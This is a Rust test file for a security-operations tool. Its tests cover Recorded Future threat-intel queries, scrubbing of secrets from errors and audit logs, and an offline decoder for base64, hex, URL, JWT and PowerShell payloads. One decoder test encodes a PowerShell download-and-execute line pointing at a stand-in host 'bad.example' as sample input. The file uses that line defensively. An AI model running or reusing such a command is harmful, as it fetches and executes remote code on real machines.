use super::*;
use crate::auth_state::AuthPhase;
use crate::commands::rbac::CallerRole;
use crate::commands::test_support::{set_role, TestWorkspace};
use soclens_storage::audit_repo;
use wiremock::matchers::{method, path};
use wiremock::{Mock, MockServer, ResponseTemplate};

fn synthetic_rf_token() -> String {
    ["rf_", "tok_", "unit_", "991122334455"].concat()
}

fn synthetic_dsn() -> String {
    [
        "postgres://",
        "svc:",
        "hunter-pw@",
        "127.0.0.1:5432/soclens",
    ]
    .concat()
}

fn encode_b64_standard(bytes: &[u8]) -> String {
    const TABLE: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::with_capacity(bytes.len().div_ceil(3) * 4);
    for chunk in bytes.chunks(3) {
        let b0 = chunk[0] as u32;
        let b1 = chunk.get(1).copied().unwrap_or(0) as u32;
        let b2 = chunk.get(2).copied().unwrap_or(0) as u32;
        let n = (b0 << 16) | (b1 << 8) | b2;
        out.push(TABLE[((n >> 18) & 63) as usize] as char);
        out.push(TABLE[((n >> 12) & 63) as usize] as char);
        if chunk.len() > 1 {
            out.push(TABLE[((n >> 6) & 63) as usize] as char);
        } else {
            out.push('=');
        }
        if chunk.len() > 2 {
            out.push(TABLE[(n & 63) as usize] as char);
        } else {
            out.push('=');
        }
    }
    out
}

fn encode_b64url_nopad(bytes: &[u8]) -> String {
    encode_b64_standard(bytes)
        .replace('+', "-")
        .replace('/', "_")
        .trim_end_matches('=')
        .to_string()
}

async fn configure_rf(state: &AppState, base_url: &str, token: &str) {
    state
        .update_snapshot(|snap| {
            snap.settings.rf_base_url = base_url.to_string();
            snap.settings
                .custom_fields
                .insert("recorded_future_enabled".into(), "true".into());
            snap.secrets.insert(
                "rf_api_token".into(),
                zeroize::Zeroizing::new(token.to_string()),
            );
        })
        .unwrap();
}

#[tokio::test]
async fn threat_commands_fail_closed_when_vault_locked() {
    let ws = TestWorkspace::new("threat_locked");
    let state = ws.state().await;
    state.auth.lock().unwrap().phase = AuthPhase::Locked;

    assert!(probe_rf_capabilities_inner(&state).await.is_err());
    assert!(
        query_rf_cti_inner(&state, "threat_maps".into(), None, Some(5), None)
            .await
            .is_err()
    );
    assert!(
        decode_offline_payload_inner(&state, "aGVsbG8=".into(), "base64".into())
            .await
            .is_err()
    );
}

#[tokio::test]
async fn threat_commands_reject_unconfigured_rf_and_never_leak_token_or_dsn() {
    let ws = TestWorkspace::new("threat_unconf");
    let state = ws.state().await;
    set_role(&state, CallerRole::Analyst);
    let dsn = synthetic_dsn();
    state
        .update_snapshot(|snap| {
            snap.settings.rf_base_url = format!("https://api.example.invalid/?dsn={dsn}");
            snap.secrets.remove("rf_api_token");
            snap.secrets.remove("rf_token");
        })
        .unwrap();

    let err_probe = probe_rf_capabilities_inner(&state).await.unwrap_err();
    assert!(!err_probe.contains(&dsn), "DSN leaked: {err_probe}");
    let err_cti = query_rf_cti_inner(&state, "detection_rules".into(), None, Some(10), None)
        .await
        .unwrap_err();
    assert!(!err_cti.contains(&dsn), "DSN leaked: {err_cti}");

    let logs = audit_repo::list_audit_logs(&state.pool(), 20)
        .await
        .unwrap();
    assert!(logs.iter().any(|l| l.action == "probe_rf_capabilities"));
    assert!(logs.iter().any(|l| l.action == "query_rf_cti"));
    for log in &logs {
        assert!(!log.detail.contains(&dsn), "DSN leaked in audit log");
    }
}

#[tokio::test]
async fn probe_rf_capabilities_scrubs_tokens_and_audits_via_wiremock() {
    let server = MockServer::start().await;
    let tok = synthetic_rf_token();

    Mock::given(method("GET"))
        .and(path("/threat/maps"))
        .respond_with(ResponseTemplate::new(200).set_body_json(serde_json::json!({"data": []})))
        .mount(&server)
        .await;
    Mock::given(method("GET"))
        .and(path("/alert/v3"))
        .respond_with(
            ResponseTemplate::new(401).set_body_string(format!("Unauthorized token={tok}")),
        )
        .mount(&server)
        .await;
    Mock::given(method("POST"))
        .and(path("/playbook-alert/search"))
        .respond_with(
            ResponseTemplate::new(403)
                .set_body_string("Missing data permission for requested entity"),
        )
        .mount(&server)
        .await;

    let ws = TestWorkspace::new("threat_probe_wm");
    let state = ws.state().await;
    set_role(&state, CallerRole::Analyst);
    configure_rf(&state, &server.uri(), &tok).await;

    let report = probe_rf_capabilities_inner(&state)
        .await
        .expect("probe report");
    let json = serde_json::to_string(&report).unwrap();
    assert!(!json.contains(&tok), "RF token leaked in report: {json}");
    assert_eq!(report.total_probed, 11);
    assert!(report
        .capabilities
        .iter()
        .any(|c| c.id == "threat_maps" && c.active));
    assert!(report
        .capabilities
        .iter()
        .any(|c| c.id == "alerts_v3" && format!("{:?}", c.status).contains("Unauthorized")));
    assert!(report.capabilities.iter().any(|c| {
        c.id == "playbook_alerts" && format!("{:?}", c.status).contains("MissingDataPermissions")
    }));

    let logs = audit_repo::list_audit_logs(&state.pool(), 20)
        .await
        .unwrap();
    assert!(logs.iter().any(|l| l.action == "probe_rf_capabilities"));
    assert!(logs.iter().all(|l| !l.detail.contains(&tok)));
}

#[tokio::test]
async fn query_rf_cti_matches_threat_types_shape_and_scrubs_secrets() {
    let server = MockServer::start().await;
    let tok = synthetic_rf_token();

    Mock::given(method("GET"))
        .and(path("/v2/vulnerability/search"))
        .respond_with(ResponseTemplate::new(200).set_body_json(serde_json::json!({
            "data": {
                "results": [{
                    "id": "vuln_1",
                    "name": "CVE-2025-1234",
                    "risk": { "score": 89, "criticalityLabel": "Critical" },
                    "intelCard": format!("token leak {tok} on https://bad.example/x")
                }]
            }
        })))
        .mount(&server)
        .await;

    let ws = TestWorkspace::new("threat_cti_wm");
    let state = ws.state().await;
    set_role(&state, CallerRole::Analyst);
    configure_rf(&state, &server.uri(), &tok).await;

    let res = query_rf_cti_inner(
        &state,
        "vulnerabilities_v2".into(),
        Some("CVE-2025-1234".into()),
        Some(5),
        Some("acme".into()),
    )
    .await
    .expect("cti result");

    let val = serde_json::to_value(&res).unwrap();
    assert_eq!(val["module"], "vulnerabilities_v2");
    assert!(val["data"]["items"].is_array());
    assert!(val["data"]["untrusted_notice"]
        .as_str()
        .unwrap_or("")
        .contains("Untrusted"));
    let serialized = serde_json::to_string(&val).unwrap();
    assert!(!serialized.contains(&tok), "RF token leaked: {serialized}");

    assert!(
        query_rf_cti_inner(&state, "unknown_mod".into(), None, Some(5), None)
            .await
            .is_err()
    );
    assert!(
        query_rf_cti_inner(
            &state,
            "threat_maps".into(),
            Some("127.0.0.1".into()),
            Some(5),
            None
        )
        .await
        .is_err(),
        "loopback IOC filter must be rejected fail-closed"
    );
    assert!(
        query_rf_cti_inner(&state, "lists".into(), None, Some(0), None)
            .await
            .is_err()
    );
    assert!(
        query_rf_cti_inner(&state, "lists".into(), None, Some(201), None)
            .await
            .is_err()
    );
}

#[tokio::test]
async fn decode_offline_payload_enforces_size_bounds_modes_and_redaction() {
    let ws = TestWorkspace::new("threat_decode");
    let state = ws.state().await;

    // > 64 KiB rejected fail-closed with code="too_large"
    let oversized = "A".repeat(65_537);
    let too_big = decode_offline_payload_inner(&state, oversized, "base64".into())
        .await
        .expect("structured error");
    let too_big_json = serde_json::to_value(&too_big).unwrap();
    assert_eq!(too_big_json["ok"], false);
    assert_eq!(too_big_json["code"], "too_large");

    // URL expansion exceeding 64 KiB rejected fail-closed with code="output_too_large"
    let url_bomb = "%41".repeat(22_000); // 66,000 bytes input > 65,536 -> also caught as too_large
    let bomb_res = serde_json::to_value(
        decode_offline_payload_inner(&state, url_bomb, "url".into())
            .await
            .unwrap(),
    )
    .unwrap();
    assert_eq!(bomb_res["ok"], false);

    // Base64 with public + private/doc IPv4 and CVE
    let raw = "beacon http://203.0.113.10/a public 1.1.1.1 internal 10.0.0.5 CVE-2025-4321";
    let b64_res = serde_json::to_value(
        decode_offline_payload_inner(&state, encode_b64_standard(raw.as_bytes()), "base64".into())
            .await
            .unwrap(),
    )
    .unwrap();
    assert_eq!(b64_res["ok"], true);
    assert_eq!(b64_res["byteLength"], raw.len());
    let iocs = b64_res["iocs"].as_array().unwrap();
    assert!(iocs
        .iter()
        .any(|i| i["value"] == "10.0.0.5" && i["isPrivateOrReserved"] == true));
    assert!(iocs
        .iter()
        .any(|i| i["value"] == "203.0.113.10" && i["isPrivateOrReserved"] == true));
    assert!(iocs
        .iter()
        .any(|i| i["value"] == "1.1.1.1" && i["isPrivateOrReserved"].is_null()));

    // PowerShell UTF-16LE
    let ps_cmd = "IEX (New-Object Net.WebClient).DownloadString('https://bad.example/s.ps1')";
    let utf16_bytes: Vec<u8> = ps_cmd.encode_utf16().flat_map(u16::to_le_bytes).collect();
    let ps_res = serde_json::to_value(
        decode_offline_payload_inner(
            &state,
            encode_b64_standard(&utf16_bytes),
            "powershell_utf16le".into(),
        )
        .await
        .unwrap(),
    )
    .unwrap();
    assert_eq!(ps_res["ok"], true);
    assert!(ps_res["output"].as_str().unwrap().contains("bad.example"));

    // URL decode
    let url_res = serde_json::to_value(
        decode_offline_payload_inner(
            &state,
            "https%3A%2F%2Fbad.example%2Fpath%3Fa%3D1".into(),
            "url".into(),
        )
        .await
        .unwrap(),
    )
    .unwrap();
    assert_eq!(url_res["ok"], true);
    assert_eq!(url_res["output"], "https://bad.example/path?a=1");

    // Hex decode
    let hex_res = serde_json::to_value(
        decode_offline_payload_inner(&state, "68656c6c6f20736f63".into(), "hex".into())
            .await
            .unwrap(),
    )
    .unwrap();
    assert_eq!(hex_res["ok"], true);
    assert_eq!(hex_res["output"], "hello soc");

    // JWT offline inspect (header + payload, unverified, signature omitted)
    let hdr = encode_b64url_nopad(br#"{"alg":"HS256","typ":"JWT"}"#);
    let pay = encode_b64url_nopad(br#"{"sub":"analyst-1","iss":"idp.example"}"#);
    let sig_marker = ["SIG_", "NEVER_", "EXPOSED_", "9988"].concat();
    let jwt_res = serde_json::to_value(
        decode_offline_payload_inner(&state, format!("{hdr}.{pay}.{sig_marker}"), "jwt".into())
            .await
            .unwrap(),
    )
    .unwrap();
    assert_eq!(jwt_res["ok"], true);
    assert_eq!(jwt_res["unverified"], true);
    assert_eq!(jwt_res["jwtHeader"]["alg"], "HS256");
    assert_eq!(jwt_res["jwtPayload"]["sub"], "analyst-1");
    assert!(!serde_json::to_string(&jwt_res)
        .unwrap()
        .contains(&sig_marker));

    // Unsupported mode fails closed
    assert!(
        decode_offline_payload_inner(&state, "abc".into(), "eval".into())
            .await
            .is_err()
    );
}

#[tokio::test]
async fn decode_offline_flags_extended_reserved_ips_urls_ipv6_and_redacts_jwt_keys() {
    let ws = TestWorkspace::new("threat_decode_sec");
    let state = ws.state().await;

    let sample = [
        "cgnat=100.64.0.1",
        "bench=198.18.0.1",
        "doc=203.0.113.10",
        "pub=1.1.1.1",
        "v6_lo=::1",
        "v6_ula=fc00::1",
        "v6_ll=fe80::1",
        "url=http://127.0.0.1/",
    ]
    .join(" ");
    let res = serde_json::to_value(
        decode_offline_payload_inner(
            &state,
            encode_b64_standard(sample.as_bytes()),
            "base64".into(),
        )
        .await
        .unwrap(),
    )
    .unwrap();
    let iocs = res["iocs"].as_array().unwrap();
    for reserved in [
        "100.64.0.1",
        "198.18.0.1",
        "203.0.113.10",
        "::1",
        "fc00::1",
        "fe80::1",
        "http://127.0.0.1/",
    ] {
        assert!(
            iocs.iter()
                .any(|i| i["value"] == reserved && i["isPrivateOrReserved"] == true),
            "expected `{reserved}` flagged isPrivateOrReserved=true in {iocs:?}"
        );
    }
    assert!(
        iocs.iter()
            .any(|i| i["value"] == "1.1.1.1" && i["isPrivateOrReserved"].is_null()),
        "expected public 1.1.1.1 to remain unflagged in {iocs:?}"
    );

    let jwt_secret = ["opaque_jwt_", "secret_123"].concat();
    let jwt_sess = ["opaque_sess_", "456"].concat();
    let hdr = encode_b64url_nopad(br#"{"alg":"HS256","typ":"JWT"}"#);
    let pay_json = serde_json::json!({
        "sub": "analyst-1",
        "password": jwt_secret,
        "session_id": jwt_sess
    });
    let pay = encode_b64url_nopad(pay_json.to_string().as_bytes());
    let jwt_res = serde_json::to_value(
        decode_offline_payload_inner(&state, format!("{hdr}.{pay}.sig"), "jwt".into())
            .await
            .unwrap(),
    )
    .unwrap();
    assert_eq!(jwt_res["jwtPayload"]["password"], "[REDACTED]");
    assert_eq!(jwt_res["jwtPayload"]["session_id"], "[REDACTED]");
    let full = serde_json::to_string(&jwt_res).unwrap();
    assert!(!full.contains(&jwt_secret), "JWT password leaked: {full}");
    assert!(!full.contains(&jwt_sess));

    // Hyphenated and camelCase sensitive keys must also be redacted.
    let k_api = ["opaque_api_", "777"].concat();
    let k_priv = ["opaque_priv_", "888"].concat();
    let k_sid = ["opaque_sid_", "999"].concat();
    let pay2 = encode_b64url_nopad(
        serde_json::json!({
            "sub": "analyst-2",
            "api-key": k_api,
            "privateKey": k_priv,
            "session-id": k_sid
        })
        .to_string()
        .as_bytes(),
    );
    let jwt_res2 = serde_json::to_value(
        decode_offline_payload_inner(&state, format!("{hdr}.{pay2}.sig"), "jwt".into())
            .await
            .unwrap(),
    )
    .unwrap();
    assert_eq!(jwt_res2["jwtPayload"]["api-key"], "[REDACTED]");
    assert_eq!(jwt_res2["jwtPayload"]["privateKey"], "[REDACTED]");
    assert_eq!(jwt_res2["jwtPayload"]["session-id"], "[REDACTED]");
    let full2 = serde_json::to_string(&jwt_res2).unwrap();
    assert!(!full2.contains(&k_api));
    assert!(!full2.contains(&k_priv));
    assert!(!full2.contains(&k_sid));
}

#[tokio::test]
async fn probe_rf_capabilities_aborts_promptly_on_workspace_lock() {
    let server = MockServer::start().await;
    let tok = synthetic_rf_token();
    let hit_notify = std::sync::Arc::new(tokio::sync::Notify::new());
    let hit_notify_resp = std::sync::Arc::clone(&hit_notify);

    Mock::given(method("GET"))
        .and(path("/alert/v3"))
        .respond_with(move |_req: &wiremock::Request| {
            hit_notify_resp.notify_one();
            ResponseTemplate::new(429).insert_header("Retry-After", "5")
        })
        .expect(1..)
        .mount(&server)
        .await;
    Mock::given(method("POST"))
        .and(path("/playbook-alert/search"))
        .respond_with(ResponseTemplate::new(200).set_body_json(serde_json::json!({"data": []})))
        .expect(0)
        .mount(&server)
        .await;

    let ws = TestWorkspace::new("threat_probe_lock_cancel");
    let state = std::sync::Arc::new(ws.state().await);
    set_role(&state, CallerRole::Analyst);
    configure_rf(&state, &server.uri(), &tok).await;

    let state_lock = std::sync::Arc::clone(&state);
    let lock_time = std::sync::Arc::new(std::sync::Mutex::new(None));
    let lock_time_writer = std::sync::Arc::clone(&lock_time);
    let locker = tokio::spawn(async move {
        hit_notify.notified().await;
        // Wait briefly so the probe is inside its capped (500 ms max) 429 backoff sleep.
        tokio::time::sleep(std::time::Duration::from_millis(25)).await;
        *lock_time_writer.lock().unwrap() = Some(std::time::Instant::now());
        crate::commands::auth::perform_lock_workspace_sync(&state_lock);
    });

    let res = probe_rf_capabilities_inner(&state).await;
    let finished_at = std::time::Instant::now();
    locker.await.unwrap();

    let err = res.expect_err("locked workspace must abort RF probe");
    let err_low = err.to_ascii_lowercase();
    assert!(
        err_low.contains("cancel") || err_low.contains("lock"),
        "expected cancellation or lock error, got: {err}"
    );
    let locked_at = lock_time
        .lock()
        .unwrap()
        .expect("probe must hit /alert/v3 before workspace lock");
    let since_lock = finished_at.saturating_duration_since(locked_at);
    assert!(
        since_lock < std::time::Duration::from_millis(400),
        "RF probe took {since_lock:?} after workspace lock instead of aborting immediately"
    );
}
